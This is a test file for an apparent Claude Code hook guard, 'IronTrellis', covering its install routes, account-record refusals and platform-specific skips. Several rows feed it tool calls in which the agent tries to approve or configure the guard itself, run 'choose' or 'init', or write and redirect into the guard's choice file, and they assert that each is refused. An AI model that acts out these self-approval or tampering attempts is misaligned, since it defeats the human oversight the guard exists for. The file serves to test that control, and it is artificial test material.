/**
 * The two Claude Code install routes of one guard (src/route.ts; founder 4bu; the coordinator's design OK of 2026-10-23):
 * the plugin's entry point `irontrellis-hook plugin claude-code <event>` and its launcher, the route states and their
 * precedence, the choice the user makes, the guard's protection of its own switches, and two copies of the guard running
 * the same events. Every run has its own HOME (the user's Claude settings), IRONTRELLIS_HOME (the choice file) and PATH.
 */
import { test } from "node:test";
import assert from "node:assert/strict";
import { spawnSync as startSync } from "./support/spawn-guard.mjs";
import { chmodSync, cpSync, existsSync, mkdirSync, mkdtempSync, readFileSync, realpathSync, renameSync, rmSync, statSync, symlinkSync, writeFileSync } from "node:fs";
import { createHash } from "node:crypto";
import { tmpdir } from "node:os";
import { basename, delimiter, dirname, join, resolve } from "node:path";
import { fileURLToPath } from "node:url";
import { openHistoryStore } from "@ramex-labs/irontrellis";
import { HOOK_WRAPPER, codexHooksSetting, hookEntryProgram } from "../dist/index.js";
import { tracked } from "./support/tmp.mjs";
import { dirLink, fileLinkOrPremise, posixOnlyEntry, sameFileLink } from "./support/links.mjs";
import { assertFailureRefused, assertPluginRefusedOnWindows, pluginRoute, posixSh, runHookEntry as startHookEntry } from "./support/win-shell.mjs";
import { BLOCK_ON_FAILURE } from "../dist/route.js";
import { ownerOnlyModeEnforced } from "@ramex-labs/irontrellis/platform";
import { homeEnv } from "./support/home-env.mjs";
import { runBounded } from "./support/bounded-child.mjs";
import { frontIsOn } from "../bin/guard-events.mjs";
import { ACCOUNT_REFUSAL, ACCOUNT_REINSTALL as GUARD_ACCOUNT_REINSTALL, GUARD_EXEC_PREFIX } from "../dist/guard-entry.js";
import { realInstall } from "./support/step1-real-install.mjs";
// MR-586 A1: thirteen rows below drive rc.3 commands (choose 1/2/3, choose --decline, install without --scope) or read rc.3 status
// words ("route: plugin", "not set up", "guarded (plugin route)"). On Linux and macOS those commands write nothing now and the
// status comes from the account record. Each of the thirteen states the current answer word for word on those hosts and keeps
// its rc.3 body for a Windows host. MR-586 addendum 8 (4): every process this file starts runs WITH the test condition (TEST_RUN below), so none reads the OS account: macOS binds a scratch account
// home of the sandbox's own ("Installation files: no matching record"); Linux can bind none ("unverified"). launch.sh cannot carry the condition (it starts in a clean environment): see LAUNCH_SH_SKIP.
import { ACCOUNT_HOST, CHOICE_2_REFUSED, CHOICE_REFUSED, INSTALL_NEEDS_SCOPE, STATUSLINE_UNVERIFIED, assertChoiceRefused, assertInstallUsage, chooseStatus } from "./support/rc4-account-commands.mjs";
/** choose --status on an account host with no record for the project: exit 0, the whole text, nothing on standard error. */
const assertNoRecordStatus = (r, plugin, what) => { assert.equal(r.code ?? r.status, 0, what + ": " + r.stderr); assert.equal(r.stdout, chooseStatus({ files: process.platform === "darwin" ? "no matching record" : "unverified", plugin }), what); assert.equal(r.stderr, "", what); };
/** statusline on an account host with no record for the project: exit 0, the one line. */
const assertUnverifiedLine = (r, what) => { assert.equal(r.code, 0, what + ": " + r.stderr); assert.equal(r.stdout, STATUSLINE_UNVERIFIED, what); };
import { lstatSync, readdirSync } from "node:fs"; import { LINUX_ACCOUNT_SKIP, orLinuxAccountSkip, withLinuxAccountSkip } from "./support/linux-account-skip.mjs"; import { droppedPluginRouteSkip, pluginPartWithoutBodySkip } from "./support/dropped-route.mjs"; import * as seams from "#test-seams"; import { macAccountEnvironment, macProjectHome } from "./support/step1-account.mjs";
/** The directory entry at `path` (lstat: a link is an entry), or undefined. */
const entryAt = (path) => { try { return lstatSync(path); } catch { return undefined; } };
/** Every entry under `root` (links not followed): {rel, depth, dir, link, mode, uid}. */
function treeAt(root) {
  const out = [];
  const walk = (path, rel, depth) => { const st = entryAt(path); if (st === undefined) return; out.push({ rel, depth, dir: st.isDirectory(), link: st.isSymbolicLink(), mode: st.mode, uid: st.uid }); if (st.isDirectory() && !st.isSymbolicLink()) for (const n of readdirSync(path)) walk(join(path, n), rel === "" ? n : rel + "/" + n, depth + 1); };
  walk(root, "", 0);
  return out;
}

const WINDOWS = process.platform === "win32";
// MR-464: init's printed text by platform: Windows labels its commands "(PowerShell)", spells paths with backslashes and quotes
// them for PowerShell, and never shortens the home to "~" (POSIX does).
const PS = WINDOWS ? " \\(PowerShell\\)" : "";
const SEP = WINDOWS ? "\\\\" : "\\/";
const esc = (text) => text.replace(/[.*+?^${}()|[\]\\]/g, "\\$&");
/** PowerShell (the host's Windows PowerShell) reads a printed argument list back, one argument per line (as mr458's test). */
function powershellWords(printed) {
  const ps = join(process.env.SystemRoot ?? "C:\\Windows", "System32", "WindowsPowerShell", "v1.0", "powershell.exe");
  const r = bounded(spawnSync(ps, ["-NoProfile", "-NonInteractive", "-Command", `[Console]::OutputEncoding = [System.Text.UTF8Encoding]::new($false); function irontrellis { foreach ($a in $args) { [Console]::Out.WriteLine([string]$a) } }; irontrellis ${printed}`], { encoding: "utf8", timeout: LIMIT_MS }), "powershell (the printed words)");
  assert.equal(r.status, 0, r.stderr);
  return r.stdout.split(/\r?\n/).slice(0, -1);
}
/**
 * MR-464: owner-only (0600) where POSIX modes mean something (core's ownerOnlyModeEnforced). On Windows stat's mode is
 * synthesised and the product checks none (ACLs, docs/PLATFORMS.md §3): the premise is asserted, and the file is there.
 */
const assertOwnerOnly = (path) => {
  if (ownerOnlyModeEnforced()) { assert.equal(statSync(path).mode & 0o777, 0o600, path); return; }
  assert.equal(process.platform, "win32", "only Windows skips the mode"); assert.ok(statSync(path).isFile(), path);
};

const BIN = resolve(fileURLToPath(new URL("../bin/irontrellis-hook.mjs", import.meta.url)));
const PLUGIN = resolve(fileURLToPath(new URL("../../../plugins/irontrellis", import.meta.url)));
const LAUNCH = join(PLUGIN, "scripts", "launch.sh");
// MR-473: every child this file starts is bounded: a hang fails its test and names what hung instead of stalling the run (a
// launch.sh path walk that never ended stalled the Windows run at 8f82ed66 for 25 minutes).
const LIMIT_MS = 60_000;
/** MR-586 addendum 8 (4). The test condition for every child: the runner's marker and the import condition, whatever environment a row builds. On macOS a child whose HOME and state home are a sandbox's scratch account is bound to it as well; any other environment binds none, so the account cannot be read at all (never the OS account's). */
const SCRATCH = new Map();
function TEST_RUN(env) {
  if (WINDOWS) return env;
  const options = [...new Set((String(process.env.NODE_OPTIONS ?? "") + " " + String(env.NODE_OPTIONS ?? "")).split(/\s+/))].filter((o) => o !== "" && o !== "--conditions=irontrellis-test"); // the runner's own options first, as a child that inherits this process's environment gets them
  // TMPDIR: the account binding accepts a scratch home only under the process's own temporary folder. A child without TMPDIR uses /tmp,
  // while macOS gives every user a folder under /var/folders, so the child gets this run's own value (as heap-b-admission.test.mjs).
  const out = { TMPDIR: tmpdir(), ...env, IRONTRELLIS_TEST_RUN: "with-test-seams-v1", NODE_OPTIONS: [...options, "--conditions=irontrellis-test"].join(" ") };
  const account = SCRATCH.get(env.HOME);
  return account !== undefined && env.USERPROFILE === env.HOME && env.IRONTRELLIS_HOME === account.home && !options.some((o) => o.includes("step1-account-preload")) ? macAccountEnvironment(account, out) : out;
}
const spawnSync = (command, args, options) => startSync(command, args, options?.env === undefined ? options : { ...options, env: TEST_RUN(options.env) });
/** MR-586 addendum 9 (a): the hook entry as the host runs it (support/win-shell.mjs runHookEntry), with the test condition as every other child here. Until this change the rows that start the real launcher this way (failOpen on both routes, the missing pinned history, RA-06) started it WITHOUT the condition, so on macOS and Linux that process asked the OS account's own guard folder. */
const runHookEntry = (program, node, launcher, event, options) => startHookEntry(program, node, launcher, event, options?.env === undefined ? options : { ...options, env: TEST_RUN(options.env) });
// launch.sh starts in a clean environment (its line 2) and reads the OS account's own guard folder (its "guard=" line and the
// checks after it): no test condition and no scratch home reaches it. So a row that runs launch.sh runs only
//   - on a Windows host (where launch.sh refuses before it reads anything), or
//   - on a DISPOSABLE LINUX ACCOUNT, and only when the run SELECTS that path (MR-586 addendum 9 (b)), the same way as the
//     ROUTE-LAUNCH-* rows below (launchRowsGate): ROUTE_LAUNCH_ROWS=disposable-account together with
//     STEP1_REAL_INSTALL_HOME = the account's own home (support/step1-real-install.mjs realInstall: it refuses a home under
//     /Users, root, a HOME that is not the account's, and a run inside a host session). The exact command, as that account, in
//     packages/hooks, after a real install made its account.json (node test/support/step1-real-install.mjs prepare <slots> claude-code run-shell):
//       STEP1_REAL_INSTALL_HOME="$HOME" ROUTE_LAUNCH_ROWS=disposable-account node ../../scripts/with-test-seams.mjs --test --experimental-strip-types test/route.test.mjs
// Everywhere else (macOS always; Linux without that selection) the four whole launch.sh rows and every "the launch.sh part"
// are NAMED skips: skipped, never passed, and the reason names the command. Never run launch.sh on a developer machine.
const LAUNCH_SH_COMMAND = 'STEP1_REAL_INSTALL_HOME="$HOME" ROUTE_LAUNCH_ROWS=disposable-account node ../../scripts/with-test-seams.mjs --test --experimental-strip-types test/route.test.mjs';
/** True on Linux when the run selects the disposable account (both variables, and realInstall accepts the account). */
const LAUNCH_SH_DISPOSABLE = process.platform === "linux" && process.env.ROUTE_LAUNCH_ROWS === "disposable-account" && (() => { try { return realInstall() !== undefined; } catch { return false; } })();
const LAUNCH_SH_SKIP = WINDOWS || LAUNCH_SH_DISPOSABLE ? false : "launch.sh reads the OS account's own guard folder in a clean environment: it runs only on a Windows host or on a disposable Linux account, selected as that account, in packages/hooks, by: " + LAUNCH_SH_COMMAND + " (after a real install made its account.json: node test/support/step1-real-install.mjs prepare <slots> claude-code run-shell). Skipped, not passed (MR-586 addendum 8; addendum 9 (b))";
/**
 * The skip of a row that is a Linux account skip (it needs the test account, which Linux cannot bind) AND holds a "the launch.sh
 * part": with the disposable account selected the row runs on Linux for that part alone (LAUNCH_PART_ONLY: its hook-route
 * half, which needs the test account, is left out there); without the selection it is the Linux account skip, as before.
 */
const LAUNCH_PART_ONLY = LAUNCH_SH_DISPOSABLE; // since MR-586 addendum 11 item 4 one row uses it: hardening 4 (the three fail-open rows have no launch.sh body to run: LAUNCH_PART_NEEDS_PLUGIN_RECORD)
const LINUX_ACCOUNT_SKIP_BUT_LAUNCH_PART = LAUNCH_PART_ONLY ? false : LINUX_ACCOUNT_SKIP;
/** The POSIX sh for a row's launch.sh part, or undefined (the part is then a named skipped subtest, or the premise of pluginRoute). */
function launchSh(t) { if (LAUNCH_SH_SKIP === false) return pluginRoute(t, LAUNCH); t.test("the launch.sh part", { skip: LAUNCH_SH_SKIP }, () => {}); return undefined; }
// MR-586 addendum 11 item 4 (launch.sh bodies get rc.4 texts) and addendum 18 (the skips' ruling). Two whole rows have no code path left in rc.4 (confirmed against the script, by line, in each reason); three launch.sh parts are F2 named skips (the plugin route is ruled dropped). Each stays registered as a NAMED skip with its reason, never a pass:
/** MR-477 (2): the cut of a printed value. */
const LAUNCH_NO_COUNTERPART_CUT = "no 1.0.0-rc.4 counterpart: the rc.4 launch.sh reads no CLAUDE_PROJECT_DIR and prints no value of the caller's, only its own literal lines of printable ASCII (the row ROUTE-LAUNCH-TEXTS-RC4 holds that to the script), so there is no value to cut at a character boundary; multibyte values of the variable are asserted to change no answer in the row MR-473 (1). The code path is gone in 1.0.0-rc.4: plugins/irontrellis/scripts/launch.sh (141 lines) names CLAUDE_PROJECT_DIR nowhere, has no awk and no cut, and every line it prints is a literal (lines 6, 9, 10, 39, 46, 132, 135). Skipped, not passed (MR-586 addendum 18)";
/** MR-473 (3) off Windows: the drive-letter project folder. */
const LAUNCH_NO_COUNTERPART_WINDOWS = "no 1.0.0-rc.4 counterpart on a POSIX host: the rc.4 launch.sh tells Windows by /usr/bin/uname -s alone (MINGW*, MSYS*, CYGWIN*) and reads no CLAUDE_PROJECT_DIR, so a drive-letter project folder gets no Windows answer here; drive-letter values are asserted to change no answer in the row MR-473 (1). The POSIX code path is gone in 1.0.0-rc.4: plugins/irontrellis/scripts/launch.sh:35-43 decides by uname alone and the script names CLAUDE_PROJECT_DIR nowhere; the Windows answer itself is still there (lines 38-41) and the row runs on a Windows host. Skipped, not passed (MR-586 addendum 18)";
/** The launch.sh part of the three fail-open rows (failOpen through both routes; the missing pinned history; RA-06): WHY it has no rc.4 body. Since MR-586 addendum 18 the part's skip is the F2 reason (pluginPartWithoutBodySkip); this text is the fallback on a system the F2 helper does not answer for. */
const LAUNCH_PART_NEEDS_PLUGIN_RECORD = "no rc.4 body can run: what this row claims of the plugin route (fail-open, a rollback, the guard's own protective reasons) is decided by the guard only for a project with a PLUGIN-route record, approved by install claude-code --plugin [--fail-open] typed in the operator's terminal; neither the test account nor the real-install harness (support/step1-real-install.mjs) makes one (both: the hook route only). Through launch.sh a project without one gets the guard's account refusal, whatever its failOpen: that is the row ROUTE-LAUNCH-600. Skipped, not passed (MR-586 addendum 18)";
/** The launch.sh part of such a row: on a Windows host as before (pluginRoute asserts launch.sh's refusal there); everywhere else the named skipped subtest. Always undefined: no launch.sh half follows. */
function launchPartUnreachable(t) { if (WINDOWS) return pluginRoute(t, LAUNCH); t.test("the launch.sh part", { skip: pluginPartWithoutBodySkip(["plugin", "claude-code", "PreToolUse"]) || LAUNCH_PART_NEEDS_PLUGIN_RECORD }, () => {}); return undefined; }
/** macOS: the operator's approval of the sandbox's project in its scratch account (s.approve below; the first is the existing checkout publisher's). Returns false where no account can be bound (Linux): the caller keeps the rows it can show there. */
function publishScratch(s) { return s.approve(); }
const STATUSLINE_RECORDED = "IronTrellis: recorded hook (project), fail-open off, session unchecked\n"; // src/cli.ts statusline, a record for the project
function bounded(r, what) { assert.notEqual(r.error?.code, "ETIMEDOUT", what + " hung past " + LIMIT_MS / 1000 + " s"); return r; }
const RISK = "--i-understand-same-user-risk";
const fresh = (prefix) => realpathSync(tracked(mkdtempSync(join(tmpdir(), prefix))));

// MR-586 addendum 9 (a) (Coordinator ruling, 20 Dec 2026). Since 1.0.0-rc.4, on macOS and Linux a project file is what the
// account approved, byte for byte, for ONE host and ONE route; fail-open comes from that approval alone; the project is found
// from the event's cwd and the hook's settings come from the record, never from the caller's environment. The operator
// approves with "install <agent> --scope project --dir <project> [--fail-open] --write" in their own terminal, which a test
// cannot run (it needs a terminal and refuses a test run). So on macOS a sandbox stands in for it, as support/mac-account.mjs
// approve does: the first approval publishes the project in the sandbox's scratch account (before its first host event, or
// when a row calls s.approve); a LATER one (the project file changed, fail-open switched) makes a SECOND scratch account home
// beside the first, publishes the project there AS IT IS NOW, carries the rest of the account's files over, and binds the
// later processes to it. No record is rewritten and no check is relaxed. The fixture publishes records of the hook route
// only: a plugin-route event has no record here and gets the fixed account refusal.
const REPUBLISH = fileURLToPath(new URL("./support/mac-account-republish.mjs", import.meta.url));
/**
 * Copies a tree the way an install in place keeps it: types, bytes, times AND folder modes. fs.cpSync alone is not enough on
 * both Nodes: Node 22.18 makes the destination folders with the default mode (0755 under umask 022) where Node 24.22 keeps the
 * source's (0700), and the front refuses a state folder that is not the account's private one ("could not reserve a place on
 * this route [HOOK_STILL_WORKING]"). So each copied folder is given its source's mode.
 */
function keepTree(from, to) {
  cpSync(from, to, { recursive: true, force: false, errorOnExist: true, preserveTimestamps: true, verbatimSymlinks: true });
  const modes = (a, b) => { const st = lstatSync(a); if (!st.isDirectory()) return; chmodSync(b, st.mode & 0o7777); for (const name of readdirSync(a)) modes(join(a, name), join(b, name)); };
  modes(from, to);
}
const HOST_EVENT = (args) => ["claude-code", "codex", "cursor", "plugin"].includes(args[0]);
/** The one refusal of a project the account does not (or no longer) approve, of a host or route without a record (src/guard-entry.ts ACCOUNT_REFUSAL), and the one a session start without a usable entry gets (ACCOUNT_REINSTALL). */
const CONFIG_UNVERIFIED = "IronTrellis could not verify this project's hook configuration. The call is refused. Upgrading means reinstalling. Run irontrellis-hook install in your own terminal.";
const ACCOUNT_REINSTALL = "IronTrellis needs a new hook installation for this account. Upgrading means reinstalling. Run irontrellis-hook install in your own terminal.";
/** A Claude Code tool call refused for the account record: exit 2, nothing on stdout, exactly the fixed sentence in Claude Code's block form. */
function assertUnapproved(r, what) {
  assert.equal(r.code ?? r.status, 2, what + ": exit 2: " + r.stdout + r.stderr);
  assert.equal(r.stdout, "", what + ": nothing on standard output");
  assert.equal(r.stderr, "\nIronTrellis · DENY: " + CONFIG_UNVERIFIED + "\n", what + ": refused for the account record, word for word");
}
/** macOS under the test condition: every sandbox has a scratch account, and the rows below state the rc.4 account answers. (Linux: named skips. Windows: the rc.3 bodies, unchanged.) */
const MAC = process.platform === "darwin" && seams.SEAMS_LIVE === true;
/** A session event (not a tool call) refused for the account: exit 1, nothing on stdout, the sentence alone on stderr. */
function assertSessionRefused(r, sentence, what) {
  assert.equal(r.code ?? r.status, 1, what + ": exit 1: " + r.stdout + r.stderr);
  assert.equal(r.stdout, "", what + ": nothing on standard output");
  assert.equal(r.stderr, sentence + "\n", what + ": the account's sentence, word for word");
}
/** A Claude Code tool call denied with exactly this reason line (exit 2, nothing on stdout). */
function assertDenyIs(r, reason, what) {
  assert.equal(r.code ?? r.status, 2, what + ": exit 2: " + r.stdout + r.stderr);
  assert.equal(r.stdout, "", what + ": nothing on standard output");
  assert.equal(r.stderr, "\nIronTrellis · DENY: " + reason + "\n", what + ": the reason, word for word");
}
// rc.4 wordings (src/protect.ts, src/hook.ts): the operator commands an agent may not run, and an event that cannot be read.
const PLUGIN_APPROVAL_ONLY = "Only you can approve the plugin. Run irontrellis-hook install claude-code --plugin with the appropriate scope in your own terminal. (PROTECTED_COMMAND)";
const INIT_OPERATOR_ONLY = "Only you can prepare this project. Run irontrellis-hook init in your own terminal. Run install separately to approve the hooks. (PROTECTED_COMMAND)";
const INPUT_INVALID = "The hook input could not be read. [HOOK_INPUT_INVALID] Nothing was changed. Next: Check that the host sends the expected event and runs the hook installed for this agent. Run irontrellis doctor in your own terminal before retrying the call.";
/** choose --status with a hook-route record of the project (src/cli.ts): the whole text. */
const recordedStatus = (files, failOpen = false) => "Legacy preference: none\nRecorded route: hook (project), fail-open " + (failOpen ? "ENABLED" : "off") + "\nInstallation files: " + files + "\nHost activation was not checked.\nirontrellis-hook install claude-code --scope project --dir <project>\n";
/**
 * MR-586 addendum 9 (a), the ruling's "do not paper over it": an expectation of a row that rc.4 no longer meets (a refusal
 * that became an allow, a claim of the title that cannot be reached) is NOT rewritten to the new behaviour. It is run as it
 * was, noted, and the row goes on, so everything else the row asserts is still asserted; at its end the row FAILS and
 * lists what it noted. Each is a finding for the Coordinator, named in the Builder's report.
 */
function findings() {
  const list = [];
  return {
    note(label, expectation) { try { expectation(); } catch (e) { if (!(e instanceof assert.AssertionError)) throw e; list.push(label + " :: " + String(e.message).split("\n")[0].slice(0, 240)); } },
    end() { assert.deepEqual(list, [], "rc.4 FINDINGS (MR-586 addendum 9 (a)): expectations of this row that 1.0.0-rc.4 does not meet"); },
  };
}
/** The fixture publishes hook-route records only (support/account-home.mjs), so a row whose subject is a session ADMITTED on the plugin route cannot make that admission here. */
const NO_PLUGIN_RECORD = "the test account holds no plugin-route record (the fixture publishes the hook route only): the plugin route's part of this row cannot be shown here";
/** The name of the subtest that holds a row's plugin-route part (MR-586 addendum 12): skipped with the F2 reason of support/dropped-route.mjs droppedPluginRouteSkip once the plugin route leaves the frozen route list; run and asserted while it is listed. Never a pass by omission. */
const PLUGIN_PART = "the plugin route's part";
/**
 * macOS: the history made unreadable by its mode (EACCES). rc.4 takes a history that is no longer a regular file (the
 * directory of unreadableHistory) or is gone as "not the approved history" and answers the account refusal before any
 * fail-open question arises; the read failure that fail-open is about is a file this user cannot open. Premise: not root.
 */
function unopenableHistory(s) {
  const history = historyOf(s);
  assert.notEqual(process.getuid(), 0, "premise: not root (root opens a file of any mode)");
  chmodSync(history, 0o000);
  return history;
}

/** A sandbox: a home (with .claude), a state home, a bin directory on PATH holding `irontrellis-hook` → BIN, and a project. On macOS home and state home are the scratch account's CURRENT ones (they change at a second approval: read s.home, s.state, s.env and s.choiceFile when used). */
function sandbox() {
  const root = fresh("irontrellis-route-"), bin = join(root, "bin"), project = join(root, "project");
  let account = process.platform === "darwin" && seams.SEAMS_LIVE === true ? macProjectHome(root) : undefined;
  const approvals = [], SETTINGS = { "claude-code": ".claude/settings.json", codex: ".codex/hooks.json", cursor: ".cursor/hooks.json" };
  if (account) SCRATCH.set(account.user, account);
  const s = {
    root, bin, project,
    get home() { return account?.user ?? join(root, "home"); },
    get state() { return account?.home ?? join(root, "state"); },
    get choiceFile() { return join(s.state, "route-choices.json"); },
    get env() { return { ...homeEnv(s.home), IRONTRELLIS_HOME: s.state, PATH: `${bin}${delimiter}${dirname(process.execPath)}${delimiter}/usr/bin${delimiter}/bin`, CLAUDE_PROJECT_DIR: project, NO_COLOR: "1" }; },
    get approved() { return approvals.length; },
  };
  for (const d of [s.home, ...(account ? [] : [s.state]), bin, project]) mkdirSync(d, { recursive: true }); // the scratch account's state home (<home>/.irontrellis) is left for the product to make, as in a new account
  posixOnlyEntry(BIN, join(bin, "irontrellis-hook")); // MR-464: launch.sh's PATH lookup; a standard Windows user gets a sh script
  // The approval (see above) of the project at dir (a folder directly under the sandbox's root) for one host. False where no account can be bound (Linux, Windows): nothing is done.
  s.approve = ({ failOpen = false, agent = "claude-code", dir = project } = {}) => {
    if (account === undefined) return false;
    const earlier = approvals.at(-1), target = earlier === undefined ? account : macProjectHome(root), settingsFile = join(dir, SETTINGS[agent]);
    if (earlier !== undefined) {
      assert.equal(readFileSync(earlier.settingsFile, "utf8"), earlier.written, "the host settings the earlier approval wrote are unchanged (" + earlier.settingsFile + ")");
      rmSync(earlier.settingsFile); // its entry names the earlier home's launcher
      SCRATCH.set(target.user, target);
    }
    const options = { failOpen, hostFolder: existsSync(dirname(settingsFile)), stateHome: existsSync(target.home) };
    const r = bounded(spawnSync(process.execPath, [REPUBLISH, agent, JSON.stringify(options)], { cwd: dir, encoding: "utf8", env: { ...homeEnv(target.user), IRONTRELLIS_HOME: target.home, PATH: s.env.PATH, NO_COLOR: "1" }, timeout: LIMIT_MS }), "the checkout publisher");
    assert.equal(r.status, 0, "the checkout publisher: " + r.stdout + r.stderr);
    if (earlier !== undefined) { // what an install in place keeps: the account's other files (the user's Claude settings, the state home but its guard folder)
      for (const name of readdirSync(earlier.user)) if (name !== ".irontrellis") keepTree(join(earlier.user, name), join(target.user, name));
      for (const name of readdirSync(earlier.home)) if (name !== "guard") keepTree(join(earlier.home, name), join(target.home, name));
    }
    account = target;
    approvals.push({ ...target, failOpen, agent, dir, settingsFile, written: readFileSync(settingsFile, "utf8") });
    return true;
  };
  /** Before a host event of a sandbox with no approval yet, in a folder that has its irontrellis-hook.json: the first approval, for that host. What a row writes into the project between init and its first host event is what the account approves; what it changes later is NOT approved until the row calls s.approve. */
  const beforeRun = (args, cwd = project) => {
    if (account === undefined || approvals.length !== 0 || !HOST_EVENT(args)) return;
    const dir = realpathSync(cwd);
    if (existsSync(join(dir, "irontrellis-hook.json"))) s.approve({ agent: args[0] === "plugin" ? args[1] : args[0], dir });
  };
  s.run = (args, { stdin = "", cwd = project, extra = {} } = {}) => {
    beforeRun(args, cwd);
    const r = bounded(spawnSync(process.execPath, [BIN, ...args], { cwd, input: stdin, encoding: "utf8", env: { ...s.env, ...extra }, timeout: LIMIT_MS }), "irontrellis-hook " + args.join(" "));
    let json; try { json = r.stdout.trim() === "" ? undefined : JSON.parse(r.stdout); } catch { json = undefined; }
    return claudeDeny(args, { code: r.status, stdout: r.stdout, stderr: r.stderr, json });
  };
  // MR-475 (3): the child is bound to its call: past 60 s it is killed with its process group, and the wait names the command.
  s.runAsync = (args, stdin) => { beforeRun(args); return runBounded(process.execPath, [BIN, ...args], { cwd: project, env: TEST_RUN(s.env), stdio: ["pipe", "pipe", "pipe"] },
    { input: stdin, limitMs: LIMIT_MS, what: "irontrellis-hook " + args.join(" ") }).then(({ code, stdout, stderr }) => ({ code, stdout, stderr })); };
  s.plugin = (event, payload, extra) => s.run(["plugin", "claude-code", event], { stdin: JSON.stringify(payload), extra });
  s.hook = (event, payload) => s.run(["claude-code", event], { stdin: JSON.stringify(payload) });
  s.init = (allow) => { const r = s.run(["init", "--agent", "claude-code", RISK, ...(allow === undefined ? [] : ["--allow", allow, "--expires", "+1d"])]); assert.equal(r.code, 0, r.stderr); return r; };
  s.settings = (file, doc) => { mkdirSync(dirname(file), { recursive: true }); writeFileSync(file, `${JSON.stringify(doc, null, 2)}\n`); };
  return s;
}
/**
 * A Claude Code PreToolUse deny, on either route, is exit 2 with the reason on stderr and nothing on stdout (the
 * coordinator's GO for proposal A): such a reply is given the deny's JSON shape so the checks below
 * read it alike, and a deny that comes back as JSON, or at exit 0, fails at once.
 */
function claudeDeny(args, r) {
  const at = args.indexOf("claude-code");
  if (at < 0 || args[at + 1] !== "PreToolUse") return r;
  assert.notEqual(r.json?.hookSpecificOutput?.permissionDecision, "deny", `a Claude Code deny must be exit 2, not JSON: ${r.stdout}`);
  if (r.code !== 2 || r.stdout !== "") return r;
  assert.match(r.stderr, /^\nIronTrellis · DENY: /, "a Claude Code deny's stderr starts with a newline (its own line under Claude Code's label), then the state word");
  return { ...r, json: { hookSpecificOutput: { hookEventName: "PreToolUse", permissionDecision: "deny", permissionDecisionReason: r.stderr.slice(1).split("\n")[0] } } };
}
const ev = {
  start: (s, session = "cc-1", source = "startup") => ({ session_id: session, cwd: s.project, hook_event_name: "SessionStart", source }),
  tool: (s, tool_name, tool_input, session = "cc-1", tool_use_id = "toolu_1") => ({ session_id: session, cwd: s.project, hook_event_name: "PreToolUse", tool_name, tool_input, tool_use_id }),
  stop: (s, session = "cc-1") => ({ session_id: session, cwd: s.project, hook_event_name: "Stop", stop_hook_active: false }),
};
const decision = (r) => r.json?.hookSpecificOutput?.permissionDecision;
/** "init" did its work: exit 0 and the history id it prints. A child that fails before it starts then shows its own error, not only "1 !== 0". */
const assertPrepared = (r) => { assert.equal(r.code, 0, "init: " + r.stdout + r.stderr); assert.match(r.stdout, /\n {2}history id {2}0x[0-9a-f]{64}\n/, "init prints the history id"); };
const assertDeny = (r, why) => { assert.equal(r.code, 2, `exit 2: ${r.stdout}${r.stderr}`); assert.equal(r.stdout, ""); assert.equal(decision(r), "deny", r.stdout + r.stderr); assert.match(r.stderr, /^\nIronTrellis · DENY: /, r.stderr); if (why !== undefined) assert.match(r.json.hookSpecificOutput.permissionDecisionReason, why); };
const assertQuiet = (r) => { assert.equal(r.code, 0, r.stderr); assert.equal(r.stdout, "", r.stdout); };
const historyOf = (s) => resolve(s.project, JSON.parse(readFileSync(join(s.project, "irontrellis-hook.json"), "utf8")).history);
const typesOf = (s) => openHistoryStore(historyOf(s)).state().events.map((e) => e.type);

/** A directory produces ENOTREGULAR/READ_UNAVAILABLE even for a privileged test
 * runner. Removing a pinned file instead is a rollback finding, not this case.
 * Keep the original bytes and all pins; do not remove anti-rollback evidence. */
function unreadableHistory(s) {
  const history = historyOf(s);
  renameSync(history, `${history}.aside`);
  mkdirSync(history);
  return history;
}

// ---------------------------------------------------------------- states A and B

test("rc.4, no account record (there is no undecided state, no notice and no choice): the plugin's entry answers every session start (startup, resume, clear and after a compaction) with the reinstall sentence, refuses every tool call and Stop for the account, nothing is left to the host, and no choice file is written (MR-545 item 4; addendum 01 F5)", { skip: LINUX_ACCOUNT_SKIP }, () => {
  if (MAC) {
    // rc.4 (MR-586 addendum 9 (a)): there is no "undecided" state, no notice and no choice. A project with no account record
    // gets the account's fixed sentences from the plugin's entry: every session start (a compaction's too) the reinstall
    // sentence, every tool call the refusal (nothing is left to the host), every other event the refusal at exit 1.
    const a = sandbox();
    for (const source of ["startup", "resume", "clear", "compact"]) assertSessionRefused(a.plugin("SessionStart", ev.start(a, "cc-1", source)), ACCOUNT_REINSTALL, "SessionStart (" + source + ")");
    for (const [what, tool, input] of [["an ordinary Write", "Write", { file_path: join(a.project, "a.txt"), content: "x" }], ["an ordinary shell command", "Bash", { command: "ls -la" }],
      ["choose --decline", "Bash", { command: "irontrellis-hook choose --decline" }], ["choose 2", "Bash", { command: "irontrellis-hook choose 2" }], ["choose 1", "Bash", { command: "irontrellis-hook choose 1" }],
      ["init", "Bash", { command: "irontrellis-hook init --agent claude-code" }], ["a Write of the choice file", "Write", { file_path: a.choiceFile, content: "{}" }], ["a redirection into the choice file", "Bash", { command: "echo '{}' > " + a.choiceFile }]]) assertUnapproved(a.plugin("PreToolUse", ev.tool(a, tool, input)), what);
    assertSessionRefused(a.plugin("Stop", ev.stop(a)), CONFIG_UNVERIFIED, "Stop");
    assert.equal(existsSync(a.choiceFile), false, "no choice file was written");
    return;
  }
  const s = sandbox();
  const start = s.plugin("SessionStart", ev.start(s));
  assert.equal(start.code, 0);
  // RA-05: resume and clear show it again, as the docs now say.
  for (const source of ["resume", "clear"]) assert.match(s.plugin("SessionStart", ev.start(s, "cc-1", source)).json.systemMessage, /Choose one/, source);
  assert.match(start.json.systemMessage, /not set up here\. Choose one: type it here with the `!` prefix, or run it in your own terminal:/);
  assert.match(start.json.systemMessage, /1\. ! irontrellis-hook choose 1 +proceed without IronTrellis/);
  assert.match(start.json.systemMessage, /2\. ! irontrellis-hook choose 2 +set IronTrellis up here \(the plugin route/);
  assert.match(start.json.systemMessage, /3\. ! irontrellis-hook choose 3 +use the hook route/);
  assert.match(start.json.systemMessage, /`! irontrellis-hook choose --status`/);
  // The agent is told what to say if the session ends with no choice (founder's live check 01), and not to choose itself.
  const context = start.json.hookSpecificOutput.additionalContext;
  assert.match(context, /^The user has been told: IronTrellis is enabled for /);
  assert.match(context, /Only the user may make this choice: do not run `irontrellis-hook choose`, `init` or `pin-runtime` yourself/);
  assert.match(context, /Your choice about IronTrellis for this project hasn't been made yet, so you'll see this setup prompt next time, unless you run `! irontrellis-hook choose 1` \(or 2 or 3\)\./);
  assertQuiet(s.plugin("SessionStart", ev.start(s, "cc-1", "compact")));
